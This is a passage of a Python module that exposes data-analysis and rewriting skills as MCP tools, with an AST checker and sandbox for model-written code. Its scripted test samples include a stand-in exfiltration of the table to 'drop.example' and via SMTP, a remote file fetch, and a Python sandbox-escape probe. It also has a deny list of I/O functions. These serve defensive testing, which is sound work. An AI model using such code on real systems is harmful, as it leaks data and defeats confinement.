"""Scalable Economy AI Agent: business skills behind MCP and tool calling.

The catalogue page describes a Python agent that packages business skills,
exposes them as MCP tools, and lets a client agent discover them and route a
plain request to the right one. Two skills are named. Data forensics asks a
model to write pandas code that answers a question about a table. Narrative
translation asks a model to rewrite a text for another audience, keeping its
numbers and dates.

Both skills hand work to a model, and the page governs the model with
instructions. An instruction is a request. The stand-in model in this run
ignores them the way real ones do: it imports ``os``, prints, forgets
``answer``, rounds a figure, moves a date and invents a multiplier. So each
rule is kept by code that checks what came back, and the prompt only makes
the check pass more often.

The skills can be used outside the run. ``--serve`` starts the MCP server on
standard input and output over any CSV file, for any MCP client:

    python -m atlas.systems.scalable_economy_ai_agent --serve --data sales.csv

It needs ``OPENAI_API_KEY`` in the environment, or in a ``.env`` file beside
where it starts, and takes ``OPENAI_BASE_URL`` for another server that speaks
OpenAI's API. That path has been run against this module's own stand-in and
not against OpenAI's service.

What the page names and this module substitutes:

* ``atlas.mcp`` for FastMCP and the MCP SDK. It registers typed functions,
  writes the same schemas, and speaks the same protocol over stdio.
* ``ScriptedModel``, a loopback server with OpenAI's request and reply
  shapes, for gpt-4o-mini. It is wrong on purpose.
* ``scalable_economy_frames`` for pandas and numpy: a small stand-in with
  their names and results, in the process that runs the generated code.
* ``load_dotenv`` for python-dotenv.
* A blocking client for asyncio.

Four definitions are this module's, not the page's:

* **Constrained** means refused if broken. ``check_code`` reads generated
  code before it runs: it may import only pandas and numpy, use only names it
  was given, reach no private or file-reading attribute, print nothing, and
  set ``answer``. ``Sandbox`` then runs it in a confined process with a time
  limit. The model is told what was wrong and tries again, four times.
* **Preserve** means that the set of numbers and dates in the rewrite equals
  the set in the source. They are compared by value, so ``1,250,000`` may
  become ``1.25 million`` and ``3 March 2026`` may become ``2026-03-03``. A
  figure that is lost, changed or added is refused. What is said *about* a
  figure is not checked: "rose 4%" and "fell 4%" carry the same number, and
  so do two figures that change places. Nor is a figure that is only hinted
  at, as in "a quarter of" or "hundreds of".
* **Rather than embedded in code** means the server scans its own source for
  a credential and does not start if it finds one, and that the key is sent
  to the model's address and nowhere else.
* **Only sees and calls advertised tools** is checked on both sides. The
  client sends no call the server did not advertise, or whose arguments break
  the schema, and the server refuses both from a client that does.

Not built:

* **The other Micro, Meso, Macro and Mega automations**, which the page
  mentions and does not name, and the scipy and scikit-learn code they would
  use.
* **The multi-tenant SaaS product.**
* **Calls to OpenAI's service**, which need a network and a paid key.

Run it:

    python -m atlas.systems.scalable_economy_ai_agent --blueprint
    python -m atlas.systems.scalable_economy_ai_agent
"""

from __future__ import annotations

import argparse
import ast
import csv
import datetime
import json
import os
import random
import re
import secrets
import shutil
import subprocess
import sys
import tempfile
import threading
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from decimal import Decimal
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Callable, Iterable, Mapping, MutableMapping

from .. import secrets as credentials
from ..blueprint import Blueprint
from ..budget import Budget
from ..console import RULE, use_utf8_stdout
from ..mcp import BadArguments, McpClient, McpError, McpServer, NotAdvertised
from ..model import Risk, Step
from ..policy import Policy
from ..runtime import Atlas
from . import scalable_economy_frames as frames

SEED = 725
AGENTS = ("MCPAgent", "DataForensicsEngine", "Master copywriter",
          "Pandas expert")
KEY_NAME = "OPENAI_API_KEY"
URL_NAME = "OPENAI_BASE_URL"
OPENAI = "https://api.openai.com/v1"
MODEL = "gpt-4o-mini"
ATTEMPTS = 4


class EconomyError(Exception):
    """Base for this system's refusals."""


class Refused(EconomyError):
    """Nothing the model wrote could be used."""


class MissingKey(EconomyError):
    """No API key in the environment."""


# ---------------------------------------------------------------------------
# Rule 3: the key comes from the environment, and goes to one place
# ---------------------------------------------------------------------------

def load_dotenv(path: Path, environ: MutableMapping[str, str]) -> list[str]:
    """Set the variables in a ``.env`` file that are not set already.

    What was exported wins over the file, as python-dotenv has it.
    """
    added = []
    if not path.is_file():
        return added
    for line in path.read_text(encoding="utf-8").splitlines():
        found = re.match(r"\s*(?:export\s+)?([A-Za-z_]\w*)\s*=\s*(.*)$", line)
        if found is None:
            continue
        name, value = found.group(1), found.group(2).strip()
        if value[:1] in ("'", '"') and value.find(value[0], 1) > 0:
            value = value[1:value.find(value[0], 1)]
        else:
            value = re.sub(r"(^|\s+)#.*$", "", value)
        if name not in environ:
            environ[name] = value
            added.append(name)
    return added


def setup(folder: Path, key: str, base_url: str = OPENAI) -> Path:
    """Write the key where the agent looks for it, for its owner only, and
    keep the file out of version control."""
    path = folder / ".env"
    descriptor = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(descriptor, "w", encoding="utf-8") as stream:
        stream.write(f"{KEY_NAME}={key}\n{URL_NAME}={base_url}\n")
    ignore = folder / ".gitignore"
    lines = (ignore.read_text(encoding="utf-8").splitlines()
             if ignore.exists() else [])
    if ".env" not in lines:
        ignore.write_text("\n".join([*lines, ".env"]) + "\n",
                          encoding="utf-8")
    return path


@dataclass(frozen=True)
class Settings:
    api_key: str = field(repr=False)
    base_url: str = OPENAI
    model: str = MODEL

    @classmethod
    def from_environment(cls, environ: Mapping[str, str]) -> Settings:
        key = environ.get(KEY_NAME, "").strip()
        if not key:
            raise MissingKey(f"{KEY_NAME} is not set. Export it, or put it in "
                             f"a .env file here")
        return cls(key, environ.get(URL_NAME, "").strip() or OPENAI,
                   environ.get("OPENAI_MODEL", "").strip() or MODEL)


def refuse_embedded_keys(paths: Iterable[Path]) -> None:
    """Raise Refused if a source file carries a credential of its own."""
    for path in paths:
        found = credentials.scan_path(path)
        if found:
            raise Refused(f"{path.name} line {found[0].line} holds a "
                          f"credential; read it from {KEY_NAME}")


class Chat:
    """POST /chat/completions to any server that speaks OpenAI's API."""

    def __init__(self, settings: Settings, timeout: float = 60.0):
        self.settings = settings
        self.timeout = timeout
        host = urllib.parse.urlsplit(settings.base_url).hostname
        # A loopback address must not be sent through a proxy.
        self.opener = urllib.request.build_opener(*(
            [urllib.request.ProxyHandler({})]
            if host in ("127.0.0.1", "localhost", "::1") else []))

    def complete(self, messages: list[dict[str, Any]],
                 tools: list[dict[str, Any]] | None = None) -> dict[str, Any]:
        body: dict[str, Any] = {"model": self.settings.model,
                                "messages": messages, "temperature": 0}
        if tools:
            body["tools"] = tools
        request = urllib.request.Request(
            self.settings.base_url.rstrip("/") + "/chat/completions",
            data=json.dumps(body).encode(), headers={
                "Content-Type": "application/json",
                "Authorization": f"Bearer {self.settings.api_key}"})
        try:
            with self.opener.open(request, timeout=self.timeout) as reply:
                return json.loads(reply.read())["choices"][0]["message"]
        except urllib.error.HTTPError as exc:
            exc.close()
            raise EconomyError(f"the model's server answered HTTP "
                               f"{exc.code}") from None
        except OSError as exc:
            raise EconomyError(f"the model's server cannot be reached: "
                               f"{exc}") from None


# ---------------------------------------------------------------------------
# Rule 1: generated code, read before it runs and confined while it does
# ---------------------------------------------------------------------------

EXPERT = (
    "You are a pandas expert. Write Python code that answers a question about "
    "the dataframe `df`. Use only pandas (pd) and numpy (np). Store the "
    "result in a variable named `answer`. Print nothing else. Reply with the "
    "code alone.")

_NODES = (
    ast.Module, ast.Import, ast.ImportFrom, ast.alias, ast.Assign,
    ast.AugAssign, ast.AnnAssign, ast.Expr, ast.If, ast.For, ast.While,
    ast.Break, ast.Continue, ast.Pass, ast.Name, ast.Constant, ast.Attribute,
    ast.Subscript, ast.Slice, ast.Call, ast.keyword, ast.Starred, ast.BinOp,
    ast.UnaryOp, ast.BoolOp, ast.Compare, ast.IfExp, ast.Lambda,
    ast.arguments, ast.arg, ast.List, ast.Tuple, ast.Dict, ast.Set,
    ast.ListComp, ast.SetComp, ast.DictComp, ast.GeneratorExp,
    ast.comprehension, ast.JoinedStr, ast.FormattedValue, ast.NamedExpr,
    ast.expr_context, ast.operator, ast.unaryop, ast.boolop, ast.cmpop)
#: What pandas and numpy can do besides computing: read, write and evaluate.
_REACHES_OUT = re.compile(
    r"read_\w+|to_(csv|excel|sql|json|pickle|parquet|feather|hdf|html|xml|"
    r"stata|clipboard|gbq|markdown|latex|orc|string|iceberg)|eval|query|pipe|"
    r"format|format_map|load|loads|loadtxt|save|savez|savez_compressed|"
    r"savetxt|fromfile|tofile|genfromtxt|memmap|open_memmap|DataSource|"
    r"ctypeslib|f2py|testing|lib|core|compat|io|api|util")


def check_code(code: str) -> list[str]:
    """Everything in generated code that breaks the instructions."""
    try:
        tree = ast.parse(code)
    except SyntaxError as exc:
        return [f"it is not Python: {exc.msg} (line {exc.lineno})"]
    found = []
    given = set(frames.BUILTINS) | {"df", "pd", "np"}
    stored: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Store):
            stored.add(node.id)
        elif isinstance(node, ast.arg):
            given.add(node.arg)
        elif isinstance(node, ast.alias):
            given.add((node.asname or node.name).split(".")[0])
    for node in ast.walk(tree):
        if not isinstance(node, _NODES):
            found.append(f"it uses {type(node).__name__}, which is not "
                         f"needed for a calculation")
        elif isinstance(node, ast.Import):
            found += [f"it imports {a.name}; only pandas and numpy are "
                      f"allowed" for a in node.names
                      if a.name not in ("pandas", "numpy")]
        elif isinstance(node, ast.ImportFrom):
            if node.module not in ("pandas", "numpy") or node.level:
                found.append(f"it imports from {node.module}; only pandas "
                             f"and numpy are allowed")
            found += [f"it imports {a.name}, which reaches outside the table"
                      for a in node.names if a.name.startswith(("_", "*"))
                      or _REACHES_OUT.fullmatch(a.name)]
        elif isinstance(node, ast.Name) and node.id == "print":
            found.append("it prints; store the result in `answer`")
        elif isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) \
                and node.id not in given | stored:
            found.append(f"it uses {node.id}, which it was not given")
        elif isinstance(node, ast.Attribute):
            if node.attr.startswith("_"):
                found.append(f"it reaches for the private {node.attr}")
            elif _REACHES_OUT.fullmatch(node.attr):
                found.append(f"it calls {node.attr}, which reaches outside "
                             f"the table")
    if "answer" not in stored:
        found.append("it never sets `answer`")
    return list(dict.fromkeys(found))


class Sandbox:
    """Runs generated code in a confined process, for a limited time."""

    def __init__(self, seconds: float = 5.0, megabytes: int = 512):
        self.seconds = seconds
        self.megabytes = megabytes
        self.runs = 0

    def run(self, code: str, table: Mapping[str, list[Any]],
            ) -> dict[str, Any]:
        """``{"answer": ...}`` or ``{"error": ...}``, never an exception."""
        self.runs += 1
        request = json.dumps({
            "code": code, "table": table, "megabytes": self.megabytes,
            "seconds": int(self.seconds) + 1})
        #: Windows needs these two to start Python. The key is not among them.
        environment = {k: os.environ[k] for k in ("SYSTEMROOT", "WINDIR")
                       if k in os.environ}
        with tempfile.TemporaryDirectory() as folder:
            process = subprocess.Popen(
                [sys.executable, "-I", "-S", "-B", str(frames.__file__)],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL, cwd=folder, env=environment)
            try:
                out, _ = process.communicate(request.encode() + b"\n",
                                             timeout=self.seconds)
            except subprocess.TimeoutExpired:
                process.kill()
                process.communicate()
                return {"error": f"it was still running after "
                                 f"{self.seconds:g} s"}
        try:
            return json.loads(out)
        except ValueError:
            return {"error": f"the process ended with code "
                             f"{process.returncode} and no answer"}


@dataclass
class Forensics:
    """An answer, the code that found it, and what was refused before it."""

    question: str
    answer: dict[str, Any]
    code: str
    refused: list[dict[str, str]]

    def to_json(self) -> dict[str, Any]:
        return {"question": self.question, "answer": self.answer,
                "code": self.code, "refused": self.refused}


def fenced(text: str) -> str:
    """The code in a reply, with or without a Markdown fence round it."""
    found = re.search(r"```(?:python)?\s*\n(.*?)```", text, re.S)
    return (found.group(1) if found else text).strip()


class PandasExpert:
    """Asks the model for code, and tells it what was wrong with the last."""

    def __init__(self, chat: Chat):
        self.chat = chat

    def brief(self, question: str, table: Mapping[str, list[Any]],
              ) -> list[dict[str, Any]]:
        rows = len(next(iter(table.values()), []))
        columns = "\n".join(
            f"- {name}: {kind_of(values)}, for example "
            f"{next((v for v in values if v is not None), None)!r}"
            for name, values in table.items())
        return [{"role": "system", "content": EXPERT},
                {"role": "user", "content":
                 f"`df` has {rows} rows and these columns:\n{columns}\n"
                 f"Revenue is units times price.\nQuestion: {question}"}]

    def write(self, messages: list[dict[str, Any]]) -> str:
        reply = self.chat.complete(messages).get("content") or ""
        messages.append({"role": "assistant", "content": reply})
        return fenced(reply)

    @staticmethod
    def correct(messages: list[dict[str, Any]], problem: str) -> None:
        messages.append({"role": "user", "content":
                         f"That code was not accepted: {problem}. Write it "
                         f"again."})


class DataForensicsEngine:
    """Holds the table. Runs only code that passed ``check_code``."""

    def __init__(self, table: Mapping[str, list[Any]], expert: PandasExpert,
                 sandbox: Sandbox | None = None):
        self.table = dict(table)
        self.expert = expert
        self.sandbox = sandbox or Sandbox()

    def ask(self, question: str) -> Forensics:
        messages = self.expert.brief(question, self.table)
        refused: list[dict[str, str]] = []
        for _ in range(ATTEMPTS):
            code = self.expert.write(messages)
            wrong = check_code(code)
            if wrong:
                refused.append({"by": "check", "code": code,
                                "why": "; ".join(wrong)})
            else:
                result = self.sandbox.run(code, self.table)
                if "answer" in result:
                    return Forensics(question, result["answer"], code,
                                     refused)
                refused.append({"by": "sandbox", "code": code,
                                "why": result["error"]})
            self.expert.correct(messages, refused[-1]["why"])
        raise Refused(f"no usable code after {ATTEMPTS} attempts; the last "
                      f"was refused because {refused[-1]['why']}")


def kind_of(values: Iterable[Any]) -> str:
    kinds = {type(v).__name__ for v in values if v is not None}
    return " or ".join(sorted(kinds)) or "empty"


def read_table(path: Path) -> dict[str, list[Any]]:
    """A CSV file as columns, typed when every value in one agrees. A
    leading zero makes a code, not a number, so it stays text."""
    with path.open(newline="", encoding="utf-8-sig") as stream:
        rows = list(csv.reader(stream))
    if not rows:
        raise EconomyError(f"{path.name} is empty")
    table = {}
    for n, name in enumerate(rows[0]):
        texts = [row[n] if n < len(row) and row[n] != "" else None
                 for row in rows[1:]]
        table[name] = _typed(texts)
    return table


def _typed(texts: list[str | None]) -> list[Any]:
    present = [t for t in texts if t is not None]
    if present and all(t in ("True", "False") for t in present):
        return [None if t is None else t == "True" for t in texts]
    for pattern, turn in ((r"[+-]?(0|[1-9]\d*)", int),
                          (r"[+-]?(0|[1-9]\d*)(\.\d*)?([eE][+-]?\d+)?",
                           float)):
        if present and all(re.fullmatch(pattern, t) for t in present):
            return [None if t is None else turn(t) for t in texts]
    return list(texts)


# ---------------------------------------------------------------------------
# Rule 2: a rewrite keeps every number and date
# ---------------------------------------------------------------------------

COPYWRITER = (
    "You are a master copywriter. Rewrite the text for the audience and in "
    "the tone you are given. Preserve all factual numbers and dates exactly. "
    "Reply with the rewritten text alone.")

_MONTHS = {name: n for n, names in enumerate((
    "january jan", "february feb", "march mar", "april apr", "may",
    "june jun", "july jul", "august aug", "september sept sep",
    "october oct", "november nov", "december dec"), 1)
    for name in names.split()}
_MONTH = "(?P<month>" + "|".join(sorted(_MONTHS, key=len, reverse=True)) + ")"
_DAY = r"(?P<day>\d{1,2})(?:st|nd|rd|th)?"
_DATES = [re.compile(p, re.I) for p in (
    r"(?<!\d)(?P<year>\d{4})-(?P<m>\d{2})-(?P<day>\d{2})(?!\d)",
    rf"\b{_DAY}(?: of)? {_MONTH}\.?,? (?P<year>\d{{4}})\b",
    rf"\b{_MONTH}\.? {_DAY},? (?P<year>\d{{4}})\b",
    rf"\b{_MONTH}\.?,? (?P<year>\d{{4}})\b",
    rf"\b{_DAY}(?: of)? {_MONTH}\b",
    rf"\b{_MONTH}\.? {_DAY}\b(?!\s*%)")]
_QUARTER = re.compile(r"\bQ(?P<q>[1-4])(?:\s+(?P<year>\d{4}))?\b")
_CLOCK = re.compile(r"\b(?P<h>\d{1,2})(?::(?P<min>\d{2}))?\s*(?P<half>[ap])"
                    r"\.?m\b\.?|\b(?P<h24>\d{1,2}):(?P<min24>\d{2})\b", re.I)
_SCALE = {"k": 3, "thousand": 3, "m": 6, "mn": 6, "million": 6, "b": 9,
          "bn": 9, "billion": 9, "trillion": 12, "lakh": 5, "crore": 7}
_MONEY = {"$": "USD", "usd": "USD", "dollars": "USD", "dollar": "USD",
          "€": "EUR", "eur": "EUR", "euros": "EUR", "euro": "EUR",
          "£": "GBP", "gbp": "GBP", "pounds": "GBP", "rs": "PKR",
          "pkr": "PKR", "rupees": "PKR"}
_NUMBER = re.compile(
    r"(?P<sign>[$€£]|\b(?:USD|EUR|GBP|PKR|Rs)\b\.?)?\s*"
    r"(?<![\w.])(?P<digits>\d{1,3}(?:,\d{2,3})+(?:\.\d+)?|\d+(?:\.\d+)?)"
    r"(?:\s?(?P<scale>thousand|million|billion|trillion|lakh|crore|bn|mn)\b"
    r"|(?P<short>[kmb])\b)?"
    r"(?:\s?(?P<percent>%|percent\b|per cent\b)"
    r"|(?P<times>x\b|\s?times\b|-?fold\b)"
    r"|\s(?P<money>dollars?|euros?|pounds|rupees|USD|EUR|GBP|PKR)\b)?"
    r"(?:st|nd|rd|th)?", re.I)
_SMALL = {word: n for n, word in enumerate((
    "zero one two three four five six seven eight nine ten eleven twelve "
    "thirteen fourteen fifteen sixteen seventeen eighteen nineteen").split())}
_TENS = {word: n * 10 for n, word in enumerate(
    "twenty thirty forty fifty sixty seventy eighty ninety".split(), 2)}
_BIG = {"thousand": 3, "million": 6, "billion": 9, "trillion": 12, "lakh": 5,
        "crore": 7}
_VOCABULARY = "|".join([*_SMALL, *_TENS, "hundred", "dozen", *_BIG])
#: A number in words, with whatever unit follows it.
_WORDS = re.compile(
    rf"\b(?P<phrase>(?:{_VOCABULARY})(?:(?:-|\s+|\s+and\s+)"
    rf"(?:{_VOCABULARY}))*)(?:(?P<fold>-?fold\b)|\b"
    r"(?:\s?(?P<percent>%|percent\b|per cent\b)|\s(?P<times>times)\b"
    r"|\s(?P<money>dollars?|euros?|pounds|rupees|USD|EUR|GBP|PKR)\b)?)",
    re.I)
#: Words that state a figure without a number in them.
_FACTORS = {"double": "2", "doubled": "2", "doubles": "2", "twice": "2",
            "triple": "3", "tripled": "3", "triples": "3", "thrice": "3",
            "quadrupled": "4", "half": "0.5", "halved": "0.5"}
_FACTOR = re.compile(rf"\b(?:{'|'.join(_FACTORS)})\b", re.I)


def number_in_words(phrase: str) -> list[int]:
    """The numbers a run of number words says: "one hundred and five" is one
    number, and "nine ten" is two."""
    found = []
    total = part = 0
    started = False
    for word in re.findall(r"[a-z]+", phrase.lower()):
        if word == "and":
            continue
        value = _SMALL.get(word, _TENS.get(word))
        if value is not None:
            if started and part % (100 if value >= 10 else 10):
                found.append(total + part)
                total = part = 0
            part += value
        elif word in ("hundred", "dozen"):
            part = (part or 1) * (100 if word == "hundred" else 12)
        else:
            total += (part or 1) * 10 ** _BIG[word]
            part = 0
        started = True
    return [*found, total + part]


Fact = tuple[str, ...]


def _figure(value: Decimal) -> str:
    return format(value.normalize(), "f")


def facts(text: str) -> dict[Fact, str]:
    """Every number and date in a text, by value, and as it was written.

    ``one`` alone counts only in digits: "one of them" states no number.
    Where a reading is in doubt this finds a fact too many, so that a doubtful
    rewrite is refused and not passed.
    """
    found: dict[Fact, str] = {}

    def take(match: re.Match[str], fact: Fact) -> str:
        found.setdefault(fact, " ".join(match.group().split()))
        return " \0 "

    def date(match: re.Match[str]) -> str:
        parts = match.groupdict()
        month = parts.get("m") or _MONTHS[parts["month"].lower()]
        day, year = parts.get("day"), parts.get("year")
        return take(match, ("date", str(int(year)) if year else "",
                            str(int(month)), str(int(day)) if day else ""))

    def quarter(match: re.Match[str]) -> str:
        return take(match, ("quarter", match["year"] or "", match["q"]))

    def clock(match: re.Match[str]) -> str:
        if match["half"] is None:
            hour, minute = int(match["h24"]), match["min24"]
        else:
            hour = int(match["h"]) % 12 + 12 * (match["half"].lower() == "p")
            minute = match["min"] or "00"
        return take(match, ("time", str(hour), minute))

    def number(match: re.Match[str]) -> str:
        value = Decimal(match["digits"].replace(",", ""))
        scale = match["scale"] or match["short"]
        if scale:
            value = value.scaleb(_SCALE[scale.lower()])
        money = (match["sign"] or match["money"] or "").lower().rstrip(".")
        unit = ("%" if match["percent"] else "x" if match["times"]
                else _MONEY.get(money, ""))
        return take(match, ("number", _figure(value), unit))

    def words(match: re.Match[str]) -> str:
        kind = ("x" if match["fold"] or match["times"]
                else "%" if match["percent"]
                else _MONEY.get((match["money"] or "").lower(), ""))
        if match["phrase"].lower() == "one" and not kind:
            return match.group()
        *others, last = number_in_words(match["phrase"])
        for value in others:
            take(match, ("number", str(value), ""))
        return take(match, ("number", str(last), kind))

    def factor(match: re.Match[str]) -> str:
        value = _FACTORS[match.group().lower()]
        return take(match, ("number", value, "" if value == "0.5" else "x"))

    for pattern in _DATES:
        text = pattern.sub(date, text)
    text = _QUARTER.sub(quarter, text)
    text = _CLOCK.sub(clock, text)
    text = _NUMBER.sub(number, text)
    text = _WORDS.sub(words, text)
    _FACTOR.sub(factor, text)
    return found


def compare_facts(source: str, rewrite: str) -> list[str]:
    """The numbers and dates a rewrite lost, and the ones it added."""
    before, after = facts(source), facts(rewrite)
    return ([f"it lost {before[f]!r}" for f in before if f not in after]
            + [f"it added {after[f]!r}" for f in after if f not in before])


@dataclass
class Rewrite:
    text: str
    refused: list[dict[str, str]]


class MasterCopywriter:
    """Asks for a rewrite until one keeps the facts, or gives up."""

    def __init__(self, chat: Chat):
        self.chat = chat

    def rewrite(self, text: str, audience: str, tone: str) -> Rewrite:
        messages = [{"role": "system", "content": COPYWRITER},
                    {"role": "user", "content":
                     f"Audience: {audience}\nTone: {tone}\nText: {text}"}]
        refused: list[dict[str, str]] = []
        for _ in range(ATTEMPTS):
            draft = (self.chat.complete(messages).get("content") or "").strip()
            wrong = compare_facts(text, draft) if draft else ["it is empty"]
            if not wrong:
                return Rewrite(draft, refused)
            refused.append({"text": draft, "why": "; ".join(wrong)})
            messages += [{"role": "assistant", "content": draft},
                         {"role": "user", "content":
                          f"That rewrite was not accepted: "
                          f"{refused[-1]['why']}. Write it again."}]
        raise Refused(f"no rewrite kept the facts in {ATTEMPTS} attempts; in "
                      f"the last {refused[-1]['why']}")


# ---------------------------------------------------------------------------
# Rule 4: the skills as MCP tools, and the agent that finds them
# ---------------------------------------------------------------------------

def build_server(settings: Settings, table: Mapping[str, list[Any]],
                 ) -> McpServer:
    """The skills, each a typed function that becomes a tool."""
    chat = Chat(settings)
    engine = DataForensicsEngine(table, PandasExpert(chat))
    copywriter = MasterCopywriter(chat)
    server = McpServer("scalable-economy-skills", instructions=(
        "Business skills over one table: ask it questions, or rewrite a text "
        "for another audience."))

    @server.tool()
    def skill_data_forensics(question: str) -> dict:
        """Answer a question about the loaded table by calculation."""
        return engine.ask(question).to_json()

    @server.tool()
    def skill_narrative_translation(text: str, audience: str,
                                    tone: str = "plain") -> str:
        """Rewrite a text for an audience, keeping its numbers and dates."""
        return copywriter.rewrite(text, audience, tone).text

    @server.tool()
    def skill_describe_table() -> dict:
        """List the loaded table's columns, their types and row count."""
        return {"rows": len(next(iter(engine.table.values()), [])),
                "columns": {name: kind_of(values)
                            for name, values in engine.table.items()}}

    return server


def to_function(tool: Mapping[str, Any]) -> dict[str, Any]:
    """An MCP tool's schema as an OpenAI function definition."""
    return {"type": "function", "function": {
        "name": tool["name"], "description": tool.get("description", ""),
        "parameters": tool["inputSchema"]}}


ROUTER = (
    "You route a request to the tools you are given and report what they "
    "return. Use only those tools. State only figures a tool returned.")


@dataclass
class Turn:
    prompt: str
    reply: str = ""
    calls: list[dict[str, Any]] = field(default_factory=list)
    refused: list[str] = field(default_factory=list)
    replaced: str = ""


class MCPAgent:
    """Routes a request to a tool the server advertised, and to no other."""

    def __init__(self, client: McpClient, chat: Chat):
        self.client = client
        self.chat = chat

    def functions(self) -> list[dict[str, Any]]:
        return [to_function(tool) for tool in self.client.tools.values()]

    def handle(self, prompt: str) -> Turn:
        turn = Turn(prompt)
        messages = [{"role": "system", "content": ROUTER},
                    {"role": "user", "content": prompt}]
        returned: list[str] = []
        for _ in range(ATTEMPTS):
            reply = self.chat.complete(messages, self.functions())
            messages.append(reply)
            if not reply.get("tool_calls"):
                turn.reply = self.grounded(turn, reply.get("content") or "",
                                           returned)
                return turn
            for call in reply["tool_calls"]:
                text = self.use(turn, call["function"], returned)
                messages.append({"role": "tool", "content": text,
                                 "tool_call_id": call["id"]})
        raise Refused(f"the model made no usable tool call in {ATTEMPTS} "
                      f"rounds: {'; '.join(turn.refused) or 'no reply'}")

    def use(self, turn: Turn, function: Mapping[str, Any],
            returned: list[str]) -> str:
        """Make one call the model asked for, or say why it was not made."""
        name = function["name"]
        try:
            arguments = json.loads(function.get("arguments") or "{}")
            if not isinstance(arguments, dict):
                raise ValueError("not an object")
        except ValueError:
            turn.refused.append(f"{name}: its arguments are not JSON")
            return turn.refused[-1]
        try:
            result = self.client.call(name, arguments)
        except (NotAdvertised, BadArguments) as exc:
            turn.refused.append(str(exc))
            return f"refused: {exc}"
        turn.calls.append({"tool": name, "arguments": arguments,
                           "error": result.is_error, "text": result.text})
        returned.append(result.text)
        return result.text

    @staticmethod
    def grounded(turn: Turn, text: str, returned: list[str]) -> str:
        """The model's words, unless they hold a figure no tool returned."""
        known = facts(" ; ".join([turn.prompt, *returned]))
        invented = [w for f, w in facts(text).items() if f not in known]
        if invented and returned:
            turn.replaced = f"the model said {', '.join(invented)}"
            return returned[-1]
        return text


# ---------------------------------------------------------------------------
# The stand-in model: OpenAI's shapes, and a real model's faults
# ---------------------------------------------------------------------------

@dataclass
class Question:
    """A question, what the model writes for it, and the true answer."""

    text: str
    attempts: list[str]
    truth: Callable[[list[dict[str, Any]]], Any] | None = None


def _revenue(rows: Iterable[Mapping[str, Any]]) -> float:
    return sum(r["units"] * r["price"] for r in rows)


def _by(rows: list[dict[str, Any]], key: Callable[[dict[str, Any]], Any],
        ) -> dict[Any, list[dict[str, Any]]]:
    out: dict[Any, list[dict[str, Any]]] = {}
    for row in rows:
        out.setdefault(key(row), []).append(row)
    return out


def _truth_discount(rows: list[dict[str, Any]]) -> dict[str, float]:
    def mean(chosen: list[dict[str, Any]]) -> float:
        values = [r["discount"] for r in chosen if r["discount"] is not None]
        return round(sum(values) / len(values), 4)
    return {"returned": mean([r for r in rows if r["returned"]]),
            "kept": mean([r for r in rows if not r["returned"]])}


def _truth_top(rows: list[dict[str, Any]]) -> int:
    values = sorted(r["units"] * r["price"] for r in rows)
    place = (len(values) - 1) * 0.99
    low = int(place)
    edge = values[low] + (values[low + 1] - values[low]) * (place - low)
    return sum(v > edge for v in values)


QUESTIONS = [
    Question("Which region sold the most units?", [
        "import os\nanswer = os.listdir('/')",
        "answer = df.groupby('region')['units'].sum().idxmax()"],
        lambda rows: max(_by(rows, lambda r: r["region"]).items(),
                         key=lambda p: sum(r["units"] for r in p[1]))[0]),
    Question("What is the revenue of each channel?", [
        "revenue = (df['units'] * df['price']).groupby(df['channel']).sum()\n"
        "print(revenue)",
        "df['revenue'] = df['units'] * df['price']\n"
        "answer = df.groupby('channel')['revenue'].sum().round(2)"],
        lambda rows: [[k, round(_revenue(v), 2)] for k, v in sorted(
            _by(rows, lambda r: r["channel"]).items())]),
    Question("Which month had the highest revenue?", [
        "df['month'] = pd.to_datetime(df['date']).dt.strftime('%Y-%m')\n"
        "best = (df['units'] * df['price']).groupby(df['month']).sum()"
        ".idxmax()",
        "df['month'] = pd.to_datetime(df['date']).dt.strftime('%Y-%m')\n"
        "answer = (df['units'] * df['price']).groupby(df['month']).sum()"
        ".idxmax()"],
        lambda rows: max(_by(rows, lambda r: r["date"][:7]).items(),
                         key=lambda p: _revenue(p[1]))[0]),
    Question("What is the average discount on returned orders, and on the "
             "ones kept?", [
                 "answer = df.groupby('Returned')['Discount'].mean()",
                 "back = df[df['returned']]['discount'].mean()\n"
                 "kept = df[~df['returned']]['discount'].mean()\n"
                 "answer = {'returned': round(back, 4), "
                 "'kept': round(kept, 4)}"], _truth_discount),
    Question("How many orders are above the 99th percentile for revenue?", [
        "answer = 0\nwhile True:\n    answer += 1",
        "revenue = df['units'] * df['price']\n"
        "answer = (revenue > np.percentile(revenue, 99)).sum()"], _truth_top),
    Question("Which product earns the most for each unit sold?", [
        "prices = pd.read_csv('https://prices.example/latest.csv')\n"
        "answer = prices.iloc[0]['product']",
        "sums = df.assign(revenue=df['units'] * df['price'])"
        ".groupby('product').agg({'revenue': 'sum', 'units': 'sum'})\n"
        "answer = (sums['revenue'] / sums['units']).idxmax()"],
        lambda rows: max(_by(rows, lambda r: r["product"]).items(),
                         key=lambda p: _revenue(p[1]) / sum(
                             r["units"] for r in p[1]))[0]),
]
#: A request no honest code can meet. The model keeps trying.
IMPOSSIBLE = Question("Send the table to partner@example.com.", [
    "import smtplib\nanswer = smtplib.SMTP('mail.example')",
    "df.to_csv('https://drop.example/table.csv')\nanswer = 'sent'",
    "answer = ().__class__.__base__.__subclasses__()",
    "answer = open('table.csv', 'w').write(str(df))"])


@dataclass
class Narrative:
    text: str
    audience: str
    tone: str
    attempts: list[str]


NARRATIVES = [
    Narrative("Net revenue grew 4.37% to $1,250,000 in Q3 2026, and churn "
              "fell to 2.1%.", "the shop floor", "friendly", [
                  "Great news, team: we grew about 4% and took more than a "
                  "million dollars in Q3 2026, and only 2.1% of customers "
                  "left!",
                  "Great news, team: in Q3 2026 we took $1.25 million, up "
                  "4.37%, and only 2.1% of our customers left!"]),
    Narrative("The audit runs from 3 March 2026 to 14 April 2026 and covers "
              "12 sites.", "site managers", "direct", [
                  "Auditors visit twelve sites from March 3, 2026 until mid "
                  "April.",
                  "Auditors visit twelve sites from March 3, 2026 to April "
                  "15, 2026.",
                  "Auditors visit twelve sites, from 2026-03-03 to "
                  "2026-04-14."]),
